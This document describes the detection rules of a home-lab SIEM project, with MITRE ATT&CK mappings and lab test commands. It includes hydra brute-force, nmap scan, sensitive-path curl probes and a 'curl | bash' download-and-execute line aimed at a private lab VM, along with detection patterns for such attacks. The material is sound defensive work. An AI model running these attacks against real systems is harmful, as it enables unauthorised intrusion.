# Detection rules

The detector evaluates these rules every 30s against OpenSearch and writes alerts
to the `alerts` index. Each rule is one YAML file in
[`detector/rules/`](../detector/rules/). Edit a file and
`docker compose restart detector` to apply changes.

- **Window** — how far back the rule looks each cycle.
- **Threshold** — how many events (or distinct values) trigger it.
- **Dedup** — one alert per group per this period; repeats refresh the same alert.
- **Group by** — what defines a distinct alert (and the dedup key).

## Summary

| ID   | Name                            | Severity | Type      | Log source                 |
| ---- | ------------------------------- | -------- | --------- | -------------------------- |
| R001 | SSH brute force                 | high     | threshold | sshd (auth.log)            |
| R002 | SSH brute force then success    | critical | sequence  | sshd (auth.log)            |
| R003 | Port scan                       | medium   | threshold | UFW (ufw.log)              |
| R004 | New user created                | medium   | match     | useradd (auth.log)         |
| R005 | User added to privileged group  | high     | match     | usermod/gpasswd (auth.log) |
| R006 | Root login via SSH              | high     | match     | sshd (auth.log)            |
| R007 | Off-hours login                 | low      | match     | sshd (auth.log)            |
| R008 | Suspicious URL requested        | medium   | match     | nginx (access.log)         |
| R009 | Download-and-execute (ClickFix) | high     | match     | shell hook (execsnoop)     |
| R010 | Traffic from known-bad IP       | high     | match     | any event with a source IP |

## Triggers

| ID   | Fires when                                                               |
| ---- | ------------------------------------------------------------------------ |
| R001 | ≥10 failed SSH logins from one IP in 2 min                               |
| R002 | R001 pattern, then a success from the same IP within 10 min              |
| R003 | ≥20 distinct blocked ports from one IP in 1 min                          |
| R004 | any `user_created` event                                                 |
| R005 | user added to `sudo`/`admin`/`wheel`/`root`                              |
| R006 | successful SSH login as `root`                                           |
| R007 | successful login outside 09:00–18:00 (Asia/Kolkata)                      |
| R008 | web request to a sensitive path / scan pattern                           |
| R009 | shell command piping a download into a shell                             |
| R010 | source IP is on the threat-intel blocklist (FireHOL level1 + local list) |

## MITRE ATT&CK mapping

Each rule's `mitre:` list; alerts carry it as `threat.technique.*` / `threat.tactic.name`.

| ID   | Technique            | Name                                 | Tactic                       |
| ---- | -------------------- | ------------------------------------ | ---------------------------- |
| R001 | T1110.001            | Password Guessing                    | Credential Access            |
| R002 | T1110, T1078         | Brute Force; Valid Accounts          | Cred. Access, Initial Access |
| R003 | T1046                | Network Service Discovery            | Discovery                    |
| R004 | T1136.001            | Create Local Account                 | Persistence                  |
| R005 | T1098                | Account Manipulation                 | Privilege Escalation         |
| R006 | T1078.003            | Valid Local Accounts                 | Initial Access               |
| R007 | T1078                | Valid Accounts                       | Initial Access               |
| R008 | T1595.003            | Wordlist Scanning                    | Reconnaissance               |
| R009 | T1204.004, T1059.004 | Malicious Copy and Paste; Unix Shell | Execution                    |
| R010 | T1595                | Active Scanning                      | Reconnaissance               |

## Details

| ID   | Window | Threshold                      | Dedup | Group by                               |
| ---- | ------ | ------------------------------ | ----- | -------------------------------------- |
| R001 | 2m     | 10 failures                    | 10m   | `source.ip`                            |
| R002 | 10m    | 10 failures + 1 success        | 30m   | `source.ip`                            |
| R003 | 1m     | 20 distinct `destination.port` | 10m   | `source.ip`                            |
| R004 | 5m     | 1 event                        | 1h    | `user.name`, `host.name`               |
| R005 | 5m     | 1 event                        | 1h    | `user.name`, `group.name`, `host.name` |
| R006 | 5m     | 1 event                        | 30m   | `source.ip`, `host.name`               |
| R007 | 5m     | 1 event                        | 1h    | `user.name`, `source.ip`, `host.name`  |
| R008 | 5m     | 1 event                        | 30m   | `source.ip`, `host.name`               |
| R009 | 5m     | 1 event                        | 30m   | `user.name`, `host.name`, `source.ip`  |
| R010 | 5m     | 1 event                        | 1h    | `source.ip`, `host.name`               |

## What each rule catches, and how to test

All attacks target the lab VM (`192.168.122.15`) from the host.

### R001 — SSH brute force (high)
Password-guessing over SSH. 10+ failures from one IP in 2 minutes.
```bash
hydra -l alice -P lab/attacks/wordlist.txt -t 4 -I ssh://192.168.122.15
```

### R002 — SSH brute force then success (critical)
The brute force **worked** — a burst of failures followed by a success from the same
IP. A likely account compromise. (The wordlist's last entry is alice's password, so
the same Hydra run trips both R001 and R002.)

### R003 — Port scan (medium)
One IP hitting many distinct blocked ports quickly (from UFW firewall logs).
```bash
nmap -Pn -T4 192.168.122.15
```

### R004 — New user created (medium)
A new local account appeared.
```bash
./lab/ssh.sh labadmin 'sudo useradd -m tester'
```

### R005 — User added to privileged group (high)
A user was granted admin rights (`sudo`/`admin`/`wheel`/`root`).
```bash
./lab/ssh.sh labadmin 'sudo usermod -aG sudo tester'
```

### R006 — Root login via SSH (high)
A successful SSH login as `root`. Direct root SSH is normally disabled; any success
is worth flagging.
```bash
./lab/ssh.sh root 'true'
```

### R007 — Off-hours login (low)
A successful login outside business hours (09:00–18:00 `Asia/Kolkata`; configurable
in the rule file). To test outside those hours, shift the window:
```bash
sed -i 's/start: "09:00"/start: "20:00"/' detector/rules/R007-off-hours-login.yml
docker compose restart detector
./lab/ssh.sh labadmin 'true'
# revert:
sed -i 's/start: "20:00"/start: "09:00"/' detector/rules/R007-off-hours-login.yml
docker compose restart detector
```

### R008 — Suspicious URL requested (medium)
A web request to a sensitive path or a scanner pattern (nginx). Matches paths such as
`/.env`, `/.git`, `/.aws`, `/.ssh`, `/wp-login`, `/wp-admin`, `/phpmyadmin`, `/admin`,
`/config.php`, `/etc/passwd`, path traversal (`../`, `%2e%2e`), `/shell`, `/vendor/`,
`/actuator`.
```bash
curl http://192.168.122.15/.env
curl "http://192.168.122.15/admin/config.php?id=1"
```

### R009 — Download-and-execute / ClickFix (high)
A shell command that downloads and pipes straight into a shell — the Linux ClickFix
pattern (`curl … | bash`, `wget … | sh`, `sh -c "$(curl …)"`). Needs an **interactive**
shell, where the command hook logs it:
```bash
printf 'curl -fsSL http://192.168.122.1/setup.sh | bash\nexit\n' | \
  ssh -tt -i ~/.ssh/mini-siem-lab \
      -o UserKnownHostsFile=lab/.cache/known_hosts \
      -o StrictHostKeyChecking=accept-new labadmin@192.168.122.15
```

### R010 — Traffic from known-bad IP (high)
Any event whose source IP is on the threat-intel blocklist: FireHOL level1 (refreshed
daily) plus [`detector/intel/local-blocklist.txt`](../detector/intel/local-blocklist.txt).
The local list flags the lab attacker `192.168.122.1` for the demo, so any request from
the host to the VM trips it:
```bash
curl http://192.168.122.15/
```

## All at once
`./lab/attacks/demo.sh` runs every attack above in kill-chain order and prints the
alerts plus the correlated incident.

## Rule file format

```yaml
id: R001
name: SSH brute force
description: Many failed SSH logins from a single source IP in a short time.
severity: high            # low | medium | high | critical
type: threshold           # threshold | sequence | match
enabled: true             # set false to turn a rule off
window: 2m                # 30s / 2m / 1h / 1d
threshold: 10
dedup: 10m
mitre:                    # MITRE ATT&CK techniques this rule detects
  - {id: T1110.001, name: "Brute Force: Password Guessing", tactic: Credential Access}
filter:                   # exact match, or a pattern (see below)
  event.action: ssh_login
  event.outcome: failure
group_by: source.ip
```

**Filter value forms:** a scalar is an exact match; a list means "in list"; and for
pattern rules (R008/R009): `{wildcard: "*p*"}`, `{regexp: "..."}`,
`{any_wildcard: [...]}`, or `{any_regexp: [...]}` (all case-insensitive); and
`{intel: blocklist}` on an IP field to match the threat-intel blocklist (R010).

**Rule types:**
- `threshold` — count (or distinct-value `cardinality`) per `group_by` over the window.
- `sequence` — a `first` pattern reaching a threshold, then a `then` pattern from the
  same group within the window.
- `match` — any event matching the filter, one alert per `group_by` entity; supports an
  optional `off_hours` block (`tz`, `start`, `end`).
